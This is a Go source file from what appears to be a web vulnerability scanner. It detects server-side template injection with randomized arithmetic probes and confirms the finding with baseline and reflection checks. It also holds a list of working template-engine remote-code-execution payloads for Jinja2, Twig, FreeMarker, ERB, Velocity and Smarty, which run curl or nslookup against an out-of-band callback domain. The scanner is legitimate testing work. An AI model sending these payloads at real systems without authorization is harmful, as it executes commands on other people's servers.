// tachyon/internal/checks/ssti.go
//
// I-001 — Server-Side Template Injection.
//
// The XSS check was half-probing SSTI via {{marker}} / ${marker} payloads
// that only confirmed reflection, not evaluation. This check confirms
// evaluation by sending payloads whose *output differs from the source*
// — the classic {{7*7}} trick, plus engine-specific escalations.
//
// Detection strategy: for each payload P and its expected evaluated
// output E, we send param=P and check whether the body contains E AND
// does NOT contain P literally. If P appears literally, the template
// engine didn't evaluate it — that's a reflection/XSS case, handled
// elsewhere.
//
// Engines covered:
//   - Jinja2 / Twig:        {{7*7}}        → 49
//   - ERB:                  <%= 7*7 %>     → 49
//   - FreeMarker:           ${7*7}         → 49
//   - Mako:                 ${7*7}         → 49
//   - Velocity:             #set($x=7*7)$x → 49
//   - Smarty:               {math equation='7*7'}           → 49
//   - Handlebars/Mustache:  {{7*7}}  → literal (usually), so we also probe
//                           {{#with "s" as |x|}}...         (non-trivial)
//
// Because {{7*7}} is ambiguous across engines (Jinja/Twig/Handlebars),
// we include a fingerprint pass after a hit to narrow the engine down.
// That's optional for reporting the finding — evaluation alone is
// sufficient evidence.

package checks

import (
	"context"
	"crypto/rand"
	"fmt"
	"net/url"
	"strings"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type SSTI struct{}

func NewSSTI() *SSTI { return &SSTI{} }

func (s *SSTI) ID() string          { return "I-001" }
func (s *SSTI) Name() string        { return "SSTI Scanner" }
func (s *SSTI) Description() string { return "Detects server-side template injection by evaluating arithmetic payloads" }

// sstiProbe pairs a randomized payload with the expected evaluated string.
// Using per-request random factors (product >= 1000) makes the expected
// value highly distinctive — the chance of it appearing in an unrelated
// page by coincidence is negligible, and the chance of the baseline page
// already containing it is vanishingly small. Combined with the literal-
// payload guard this gives a three-way gate: expected in body, expected
// not in baseline, payload not reflected literally.
type sstiProbe struct {
	payload      string
	expected     string
	engineHint   string
	literalGuard string
}

// sstiProbeTemplate describes how to render a probe for a given pair
// of random factors. `render(a, b)` returns the payload; expected is
// always fmt.Sprint(a*b).
type sstiProbeTemplate struct {
	render     func(a, b int) string
	engineHint string
}

var sstiProbeTemplates = []sstiProbeTemplate{
	// Jinja2 / Twig / Handlebars (evaluating)
	{render: func(a, b int) string { return fmt.Sprintf("{{%d*%d}}", a, b) }, engineHint: "jinja2|twig|handlebars"},
	{render: func(a, b int) string { return fmt.Sprintf("{{ %d*%d }}", a, b) }, engineHint: "jinja2|twig|tornado"},
	// FreeMarker / Mako / JSP EL
	{render: func(a, b int) string { return fmt.Sprintf("${%d*%d}", a, b) }, engineHint: "freemarker|mako|jsp-el"},
	// ERB (Ruby) — narrow, rarely ambiguous
	{render: func(a, b int) string { return fmt.Sprintf("<%%= %d*%d %%>", a, b) }, engineHint: "erb"},
	// Velocity
	{render: func(a, b int) string { return fmt.Sprintf("#set($x=%d*%d)$x", a, b) }, engineHint: "velocity"},
	// Smarty
	{render: func(a, b int) string { return fmt.Sprintf("{math equation='%d*%d'}", a, b) }, engineHint: "smarty"},
	// Pug / Jade
	{render: func(a, b int) string { return fmt.Sprintf("#{%d*%d}", a, b) }, engineHint: "pug"},
}

// buildSSTIProbes instantiates every template with a fresh pair of
// random factors whose product is >= 1000. Each call returns a new
// slice, so baseline comparisons can't be fooled by the page containing
// last run's expected value.
func buildSSTIProbes() []sstiProbe {
	probes := make([]sstiProbe, 0, len(sstiProbeTemplates))
	for _, t := range sstiProbeTemplates {
		a, b := randFactor(), randFactor()
		payload := t.render(a, b)
		probes = append(probes, sstiProbe{
			payload:      payload,
			expected:     fmt.Sprintf("%d", a*b),
			engineHint:   t.engineHint,
			literalGuard: payload,
		})
	}
	return probes
}

// randFactor returns a random integer in [32, 99]. Two such factors
// multiplied together yield a product >= 1024, which is distinctive
// enough that incidental appearances in a page are extremely rare.
func randFactor() int {
	var b [1]byte
	_, _ = rand.Read(b[:])
	return 32 + int(b[0])%68
}

func (s *SSTI) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}
	params := ExtractParams(base)
	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire OOB probes first. Template engines that expose `os`/`system`
	// helpers (Jinja2 via attr chains, FreeMarker ObjectConstructor, ERB
	// backticks) will resolve these to shell execution, triggering a
	// callback even when arithmetic output is swallowed.
	s.fireOOB(ctx, client, base, names)

	// Baseline: pull the page once with no injection so we can reject
	// probes whose expected arithmetic output already sits in the page.
	baseRsp, _ := client.Get(ctx, ep.URL)
	var baseBody string
	if baseRsp != nil {
		baseBody = string(baseRsp.Body)
	}

	// Dedup by parameter: one SSTI finding per (endpoint, param, I-001)
	// even if several probe variants evaluate. The engine hint captured
	// on the winning probe is representative.
	reported := map[string]bool{}
	var findings []types.Finding

	for _, p := range params {
		if reported[p.Name] {
			continue
		}
		// Fresh randomized probes per parameter — the baseline check
		// becomes meaningless if two params share expected values by
		// accident.
		probes := buildSSTIProbes()

		for _, probe := range probes {
			if ctx.Err() != nil {
				if len(findings) > 0 {
					return findings, nil, nil
				}
				return nil, nil, nil
			}

			// Hard gate 1: baseline must not already contain the
			// expected product. If it does, any later "hit" is not
			// attributable to template evaluation.
			if strings.Contains(baseBody, probe.expected) {
				continue
			}

			u := *base
			q := u.Query()
			q.Set(p.Name, probe.payload)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			rsp, err := client.Get(ctx, u.String())
			if err != nil || rsp == nil {
				continue
			}
			body := string(rsp.Body)

			// Hard gate 2: expected arithmetic output must appear.
			if !strings.Contains(body, probe.expected) {
				continue
			}
			// Hard gate 3: raw payload must NOT appear verbatim — if
			// it does, the engine didn't evaluate, this is reflection.
			if probe.literalGuard != "" && strings.Contains(body, probe.literalGuard) {
				continue
			}

			// Disambiguate engine for ambiguous hints ({{...}} fires on
			// Jinja2, Twig, Handlebars, Tornado). Narrowing is best-
			// effort; if it fails we keep the ambiguous label rather
			// than falsely claiming a specific engine.
			engineLabel := s.narrowEngine(ctx, client, base, p, probe.engineHint, baseBody)

			findings = append(findings, s.buildFinding(ep.URL, u.String(), p.Name, probe, engineLabel, rsp, body))
			reported[p.Name] = true
			break
		}
	}
	if len(findings) == 0 {
		return nil, nil, nil
	}
	return findings, nil, nil
}

// narrowEngine runs an engine-specific disambiguator when the winning
// probe's engine hint covers multiple engines. It returns a refined
// label, or the original hint if disambiguation is inconclusive. The
// heuristic leans on Python-style string multiplication ({{7*'ab'}}):
//   - Jinja2 / Tornado evaluate and emit "ababababababab" (7× repeat)
//   - Twig coerces the string to 0 and emits "0"
//   - Handlebars doesn't evaluate arithmetic at all
func (s *SSTI) narrowEngine(ctx context.Context, client *httpx.Client, base *url.URL, p Param, hint, baseBody string) string {
	if !strings.Contains(hint, "jinja2") || !strings.Contains(hint, "|") {
		return hint
	}
	marker := randomHex(4)
	expected := strings.Repeat(marker, 7)
	// Don't narrow if the marker's repeat form is already in the baseline.
	if strings.Contains(baseBody, expected) {
		return hint
	}
	payload := fmt.Sprintf("{{7*'%s'}}", marker)

	u := *base
	q := u.Query()
	q.Set(p.Name, payload)
	q.Set("_tachyon", randomHex(6))
	u.RawQuery = q.Encode()

	rsp, err := client.Get(ctx, u.String())
	if err != nil || rsp == nil {
		return hint
	}
	body := string(rsp.Body)
	if strings.Contains(body, payload) {
		return hint
	}
	if strings.Contains(body, expected) {
		if strings.Contains(hint, "tornado") {
			return "jinja2|tornado"
		}
		return "jinja2"
	}
	return hint
}

// sstiOOBTemplates are engine-specific payloads that reach out to an OOB
// domain. Each %s becomes the minted callback domain. These are issued
// fire-and-forget — the scanner correlates callbacks asynchronously.
var sstiOOBTemplates = []string{
	// Jinja2 — walk subclasses to Popen
	`{{''.__class__.__mro__[1].__subclasses__()[396]('curl http://%s',shell=True,stdout=-1).communicate()}}`,
	// Twig _self filter chain (classic)
	`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("curl http://%s")}}`,
	// FreeMarker ObjectConstructor
	`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("curl http://%s")}`,
	// ERB backticks
	`<%%= %x(curl http://%s) %%>`,
	// Velocity runtime exec
	`#set($rt=$sys.getRuntime())$rt.exec("curl http://%s")`,
	// Smarty {php}
	`{php}system('curl http://%s');{/php}`,
	// DNS-only variant (universal — works if any engine resolves hostname)
	`{{''.__class__.__mro__[1].__subclasses__()[396]('nslookup %s',shell=True)}}`,
}

func (s *SSTI) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		for _, tmpl := range sstiOOBTemplates {
			if ctx.Err() != nil {
				return
			}
			payload, ok := oob.MintFor(provider, oob.Context{
				CheckID: "I-001",
				URL:     base.String(),
				Method:  "GET",
				Param:   param,
			})
			if !ok {
				return
			}
			injected := fmt.Sprintf(tmpl, payload.Domain)
			u := *base
			q := u.Query()
			q.Set(param, injected)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()
			_, _ = client.Get(ctx, u.String())
		}
	}
}

func (s *SSTI) buildFinding(
	epURL, injURL, param string,
	probe sstiProbe,
	engineLabel string,
	rsp *httpx.Response,
	body string,
) types.Finding {
	idx := strings.Index(body, probe.expected)
	start := idx - 60
	if start < 0 {
		start = 0
	}
	end := idx + len(probe.expected) + 60
	if end > len(body) {
		end = len(body)
	}
	snippet := body[start:end]

	return types.Finding{
		VulnerabilityID: "I-001",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("Server-side template injection at %s (param=%s, engine=%s)", epURL, param, engineLabel),
		Remediation:     "Never pass untrusted input into a template engine as template source. Use variable substitution APIs (context dicts) rather than string interpolation into templates, and sandbox the engine where possible.",
		Request:         types.ScanRequest{URL: injURL, Method: "GET"},
		Verification: types.Verification{
			Status:     "verified",
			Confidence: 0.95,
			Method:     "template-arithmetic-eval+baseline-diff",
		},
		Evidence: []types.Evidence{{
			Step:       "trigger",
			Title:      "Template arithmetic payload",
			URL:        injURL,
			StatusCode: rsp.StatusCode,
			Snippet:    snippet,
			Notes:      fmt.Sprintf("param=%s payload=%q eval_to=%s engine=%s", param, probe.payload, probe.expected, engineLabel),
		}},
	}
}
